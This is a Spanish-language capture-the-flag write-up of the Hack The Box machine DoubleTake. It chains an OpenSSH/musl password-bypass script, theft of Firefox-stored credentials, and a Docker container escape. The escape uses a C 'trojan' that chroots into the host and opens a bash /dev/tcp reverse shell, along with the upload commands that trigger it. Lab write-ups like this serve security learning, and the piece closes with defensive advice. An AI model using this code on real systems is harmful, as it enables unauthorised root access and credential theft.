---
title: DoubleTake
slug: doubletake
platform: Hack The Box
os: Linux
difficulty: Fácil
tags: [Linux, SSH, Docker, Web]
summary: Del acceso SSH a un contenedor Alpine a la ejecución como root mediante la extracción de archivos en Zentara.
draft: false
status: resuelta
demo: false
icon: images/icon.webp
---

## Reconocimiento

Empecé con un escaneo TCP de todos los puertos para identificar la superficie de ataque inicial. Encontré dos puertos abiertos: **22/SSH** y **80/HTTP**.

![Escaneo TCP que identifica los puertos 22 y 80 abiertos](./images/escaneo-rapido-tcp.webp)

Posteriormente, lancé un escaneo de versiones y scripts por defecto para enumerar los servicios. Nmap identificó **OpenSSH 10.6** en el puerto 22 y **nginx 1.24.0** en el puerto 80. El servicio HTTP respondió con un `401 Unauthorized` y el realm de autenticación `Zentara`, lo que indicaba que la web estaba protegida por HTTP Basic Auth. Al no tener credenciales iniciales, decidí investigar el servicio SSH.

![Versiones de SSH y HTTP y autenticación requerida por Zentara](./images/escaneo-puertos-abiertos-tcp.webp)

*Nota: Las capturas muestran direcciones IP distintas (`.248` y `.197`) porque la máquina de HTB cambió de IP entre reinicios durante la fase de reconocimiento.*

## Acceso SSH como alpine: CVE-2026-123158

La versión de OpenSSH 10.6 y la falta de un sufijo de distribución (como `Ubuntu-1ubuntu1`) me hicieron sospechar que el servicio corría sobre **musl** (la librería estándar de Alpine Linux) y sin **PAM** (Pluggable Authentication Modules). 

Para confirmar si el servicio era candidato a la vulnerabilidad **CVE-2026-123158** (conocida como *sshole*), utilicé una herramienta de detección pasiva llamada **MaSSHole**. Su salida confirmó que el servidor ofrecía autenticación por contraseña para el usuario `alpine` y que el banner era consistente con Alpine/musl, aunque no podía confirmar si el parche estaba instalado.

![Comprobación de OpenSSH con un script de detección](./images/script-masshole-openssh.webp)

### La mecánica del fallo

El bypass de autenticación es el resultado de una cadena de fallos de diseño entre OpenSSH y `musl`:

1.  **Límite de `musl`**: La función `crypt()` de `musl` limita las contraseñas a 256 bytes. Si se envía una contraseña más larga, la función falla y devuelve el string `"*"`.
2.  **El significado de `*` en Linux**: En el archivo `/etc/shadow`, un asterisco `*` indica que la cuenta está bloqueada y no tiene contraseña válida. El usuario `alpine` tiene este valor por defecto.
3.  **El bug de caché de OpenSSH**: OpenSSH tiene una mitigación contra ataques de tiempo (CVE-2016-6210) que busca un *salt* (un valor aleatorio para el hash) en otras cuentas si el campo de la contraseña es muy corto. En el primer intento, OpenSSH lee el `*` del usuario `alpine` y falla. Sin embargo, guarda el *salt* de otra cuenta en caché. En el **segundo intento**, OpenSSH vuelve a leer el `*` de `alpine`, pero esta vez usa el *salt* en caché y procesa nuestra contraseña de más de 256 bytes.
4.  **La colisión**: Al procesar la contraseña gigante, `musl` falla y devuelve `"*"`. OpenSSH compara este `"*"` con el `"*"` almacenado en `/etc/shadow` del usuario `alpine` y, al coincidir, concede el acceso.

### Explotación

Inicialmente probé a conectarme manualmente por SSH. En el primer intento de contraseña pegué una cadena de 300 caracteres `A` (generada con Python) y falló. En el segundo intento, pegué la misma cadena y el servidor me dejó entrar. 

Para automatizar este proceso de doble intento, escribí un script en Python usando `pexpect` que maneja los reintentos, evita que la sesión se quede colgada forzando un TTY real (`ssh -tt`) y gestiona los timeouts.

```python
#!/usr/bin/env python3
import pexpect
import sys
import ipaddress

# (Interfaz de usuario omitida por brevedad)

pw = "A" * 300
comando = (
    f"ssh -tt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
    f"-o PreferredAuthentications=password -o PubkeyAuthentication=no "
    f"alpine@{ip}"
)

hijo = pexpect.spawn(comando, encoding="utf-8", timeout=20)
while True:
    estado = hijo.expect(["[Pp]assword:", r"[\$#>]", "Permission denied", pexpect.EOF, pexpect.TIMEOUT])
    if estado == 0:
        hijo.sendline(pw)
    elif estado == 1:
        hijo.logfile = None
        hijo.timeout = None
        hijo.interact()
        sys.exit(0)
```

Al ejecutarlo, obtuve acceso a una shell como el usuario `alpine` dentro de un contenedor Docker.

## Enumeración del contenedor y credenciales

Una vez dentro, el prompt (`7f906e0ee8ec:~$`) y la presencia del archivo `/.dockerenv` confirmaron que estaba en un contenedor. Al revisar el directorio personal, encontré un perfil de Firefox en `.mozilla/firefox/zentara.default/`. El archivo `logins.json` contenía credenciales guardadas.

![Perfil de Firefox y contenido de logins.json](./images/usuario-alpine-archivo-json.webp)

Observé que el campo `encType` era `0`, lo que significa que no había contraseña maestra protegiendo el archivo, y los valores de usuario y contraseña estaban simplemente codificados. Al copiar el JSON y formatearlo con `jq`, confirmé que se trataba de Base64.

![Campos de usuario y contraseña en el JSON formateado](./images/decode-base64-user-password.webp)

Decodifiqué ambos valores con `base64 -d`, obteniendo el usuario `bob` y la contraseña `CorrectHorseBatteryStaple`.

![Usuario y contraseña obtenidos al decodificar los valores](./images/decode-base64.webp)

Probé estas credenciales por SSH y también funcionaron para el usuario local `bob`, lo que me permitió establecer una sesión más estable.

![Acceso SSH como bob al entorno Alpine](./images/ssh-user-bob.webp)

## Exploración de Zentara y Port Forwarding

Sabía que el servicio HTTP (Zentara) corría en el **Host Ubuntu** (puerto 80), no en el contenedor. Como estoy trabajando en un entorno WSL, tuve problemas de enrutamiento para acceder a la IP de HTB directamente. Para solucionarlo, usé el contenedor Alpine como puente montando un túnel SSH. Redirigí mi puerto local `8080` hacia la puerta de enlace de Docker (`172.17.0.1:80`), que apunta al host.

```bash
ssh -L 8080:172.17.0.1:80 bob@10.129.197.134
```

![Redirección de puerto mediante SSH hacia el servicio interno](./images/port-forwarding-ssh-contenedor.webp)

Accediendo a `http://localhost:8080` en mi navegador, vi la interfaz principal de Zentara (una plataforma de agentes de IA).

![Interfaz principal de Zentara a través del puerto redirigido](./images/zentara-index.webp)

Revisé la sección **Status** y encontré información crítica: el host ejecutaba **Docker 29.5.0** y el contenedor activo era `zentara-alpine`.

![Página de estado con la versión de Docker y el contenedor activo](./images/zentara-status.webp)

En la sección **Deploy**, descubrí un formulario que permitía subir archivos `.tar`, `.tar.gz` y `.tar.xz`, con la capacidad de especificar una ruta de extracción.

![Formulario de despliegue y formatos de archivo admitidos](./images/zentara-deploy.webp)

La documentación de la API reveló que internamente la plataforma usa la API de Docker (`PUT /containers/<id>/archive`) para extraer los archivos y que los archivos comprimidos son descomprimidos por el motor de contenedores.

![Documentación de la operación de despliegue de Zentara](./images/zentara-api-put.webp)

## Escape del contenedor: CVE-2026-41567 y el abuso de `/proc`

La versión de Docker 29.5.0 es vulnerable a **CVE-2026-41567**. Cuando Docker procesa un archivo `.tar.xz`, en lugar de buscar el binario `xz` en el sistema host, lo busca dentro de la capa de archivos del contenedor. Sin embargo, **lo ejecuta como root en el host**. Esto nos permite plantar un binario malicioso en el contenedor y hacer que el host lo ejecute.

### El mecanismo de escape con `/proc`

El binario malicioso se ejecuta con privilegios elevados en el host. El escape se logra mediante:

1.  **CAP_SYS_ADMIN**: El proceso hereda las *capabilities* del demonio de Docker, incluyendo `CAP_SYS_ADMIN`, que permite montar sistemas de archivos.
2.  **Montaje de procfs**: El troyano ejecuta `mount("proc", "/proc", "proc", 0, NULL)` para montar el sistema de archivos `proc` (que expone información de los procesos del kernel) en `/proc`.
3.  **Acceso a PID 1**: Al compartir el *PID namespace* del host, el troyano puede acceder a `/proc/1/root`, que es un enlace simbólico a la raíz del sistema de archivos del host (el proceso 1 es el `init`/`systemd`).
4.  **`chroot` final**: El troyano ejecuta `chroot("/proc/1/root")` y `chdir("/")` para escapar del contenedor, y finalmente lanza una reverse shell en el host real.

Escribí el siguiente código en C (`trojan.c`), cambiando la IP por la de mi VPN:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/10.10.14.XXX/4444 0>&1", NULL);
    return 1;
}
```

Compilé el binario de forma **estática** (`gcc -static -o xz trojan.c`) para asegurar que funcionara en el host sin depender de librerías locales. Luego empaqueté el archivo respetando la ruta interna `usr/bin/xz` para que sobrescribiera el binario legítimo:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

Aquí se ven los archivos preparados para el ataque:

![Archivos preparados para las pruebas de despliegue](./images/archivos.webp)

## Despliegue y acceso como root

Primero subí `plant.tar` al endpoint de despliegue con `workspace=/`. Como este archivo no está comprimido, Docker lo extrajo sin usar binarios externos, sobrescribiendo el `/usr/bin/xz` del contenedor.

```bash
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@plant.tar' -F 'workspace=/' http://localhost:8080/deploy
```

![Subida de plant.tar y respuesta de despliegue correcta](./images/subida-tar-xz.webp)

Luego preparé el "disparador": un archivo `.tar.xz` legítimo que obligará al motor de Docker a buscar y ejecutar el binario `xz`.

```bash
echo "test" > t
tar cf - t | xz > trigger.tar.xz
```

![Creación del archivo trigger.tar.xz](./images/trigger-xz.webp)

Subí este archivo con `workspace=/workspace`.

![Petición para subir trigger.tar.xz](./images/subida-trigger-xz.webp)

El servidor web devolvió un `500 Internal Server Error`. Esto es el comportamiento esperado: el demonio de Docker ejecutó nuestro troyano, que lanzó la reverse shell y se quedó colgado, provocando un timeout en la respuesta HTTP. En mi terminal, con Netcat a la escucha en el puerto 4444, recibí la conexión como `root` en el host.

![Subida del archivo y conexión inversa recibida como root](./images/exploit.webp)

Accedí al directorio `/root`, leí la flag final y verifiqué el nombre de la máquina host.

![Acceso al directorio de root y comprobación del nombre de la máquina](./images/root-flag.webp)

## Aprendizajes

DoubleTake es un laboratorio excelente que encadena vulnerabilidades de bajo nivel. Desde el fallo de `musl` y OpenSSH que permite un bypass de autenticación, hasta la resolución incorrecta de binarios en Docker combinada con capabilities excesivas (`CAP_SYS_ADMIN`) y namespaces compartidos.

Defensivamente, es crucial:
1.  Mantener OpenSSH y Docker actualizados.
2.  Ejecutar contenedores con el principio de mínimo privilegio (evitar `--privileged` o `CAP_SYS_ADMIN` a menos que sea estrictamente necesario).
3.  No almacenar credenciales (ni siquiera codificadas en Base64) en entornos de contenedores accesibles.
4.  Aislar los *namespaces* de PID y red cuando no sean necesarios para el funcionamiento del contenedor.